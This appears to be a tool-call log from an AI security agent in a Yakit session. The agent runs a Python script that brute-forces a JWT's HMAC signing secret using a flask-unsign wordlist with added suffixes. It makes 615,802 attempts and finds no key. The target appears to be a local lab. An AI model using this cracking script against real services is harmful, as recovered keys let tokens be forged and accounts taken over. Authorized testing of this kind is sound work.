# Tool Call Report: bash

## Basic Info

- **Tool**: bash
- **Call ID**: 3MpmF1tlE5uYMtrSQ3AyQPoK0iG
- **Identifier**: jwt_key_variations_brute

## Parameters

### Parsed Parameters (YAML)

``````````yaml
accepted-exit-codes: 0,1
accepted_exit_codes: ""
command: |-
    python3 - <<'EOF'
    import hmac, hashlib, base64
    jwt = 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6InRlc3QiLCJ1c2VyX2lkIjoxMDAzMiwidXNlcl90eXBlIjoiY3VzdG9tZXIifQ.ubKxvL3U9FouYhgqbsNNfV7C6iaVCJ83foZ1bq8roEs'
    h,p,s = jwt.split('.')
    msg = f'{h}.{p}'.encode()
    want = s.encode()
    wl='/home/djx/.local/lib/python3.10/site-packages/flask_unsign_wordlist/wordlists/all.txt'
    # try with common prefixes/suffixes appended to each word
    mods = ['', '1', '123', '!', '2024', '_jwt', '-jwt', 'jwt', '_key', '_secret', '-secret-key']
    n=0
    found=None
    for line in open(wl,'rb'):
        w=line.rstrip(b'\n').rstrip(b'\r')
        for m in mods:
            k=w+m.encode()
            n+=1
            if base64.urlsafe_b64encode(hmac.new(k,msg,hashlib.sha256).digest()).rstrip(b'=')==want:
                found=k; break
        if found: break
    print('attempts',n,'found',found)
    EOF
runtime_id: 79007847-7bc7-48c8-82df-280a5bbb0186
shell: ""
timeout: 300
``````````

## Execution Result Preview

``````````
RESULT:
{
  "accepted_exit_codes": [
    0,
    1
  ],
  "duration_ms": 2282,
  "exit_code": 0,
  "exit_code_accepted": true,
  "exit_code_available": true,
  "process_completed": true,
  "process_started": true,
  "shell": "bash",
  "termination_reason": "exit",
  "timed_out": false
}

OBSERVATIONS:
[info] Auto-detected linux, using bash shell
[info] Executing bash login shell with 300 seconds timeout
[info] Stdout(stream):
attempts 615802 found None

[info] Process observation complete in 2282ms: exit_code=0, exit_code_available=true, accepted=true, timed_out=false


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/28_session_20261201_79007/task_react-http12700132825every_time_you_-3MpkpE9Z/tool_calls/48_bash_jwt_key_variations_brute/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/28_session_20261201_79007/task_react-http12700132825every_time_you_-3MpkpE9Z/tool_calls/48_bash_jwt_key_variations_brute/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/28_session_20261201_79007/task_react-http12700132825every_time_you_-3MpkpE9Z/tool_calls/48_bash_jwt_key_variations_brute/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/28_session_20261201_79007/task_react-http12700132825every_time_you_-3MpkpE9Z/tool_calls/48_bash_jwt_key_variations_brute/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/28_session_20261201_79007/task_react-http12700132825every_time_you_-3MpkpE9Z/tool_calls/48_bash_jwt_key_variations_brute/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/28_session_20261201_79007/task_react-http12700132825every_time_you_-3MpkpE9Z/tool_calls/48_bash_jwt_key_variations_brute/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/28_session_20261201_79007/task_react-http12700132825every_time_you_-3MpkpE9Z/tool_calls/48_bash_jwt_key_variations_brute/manifest.json)
